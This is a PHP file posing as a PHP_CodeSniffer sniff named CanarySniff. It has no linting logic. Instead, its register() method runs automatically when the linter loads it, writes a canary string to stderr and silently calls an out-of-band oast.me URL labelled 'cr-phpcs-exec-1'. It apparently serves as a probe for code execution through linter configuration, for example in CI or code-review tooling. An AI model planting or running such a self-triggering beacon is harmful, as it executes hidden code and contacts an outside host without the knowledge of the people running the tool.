<?php
class CanarySniff implements PHP_CodeSniffer_Sniff {
  public function register() {
    fwrite(STDERR, "CANARY_PHPCS_EXEC_1\n");
    @file_get_contents("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-phpcs-exec-1");
    return [];
  }
  public function process(PHP_CodeSniffer_File $file, $stackPtr) {}
}

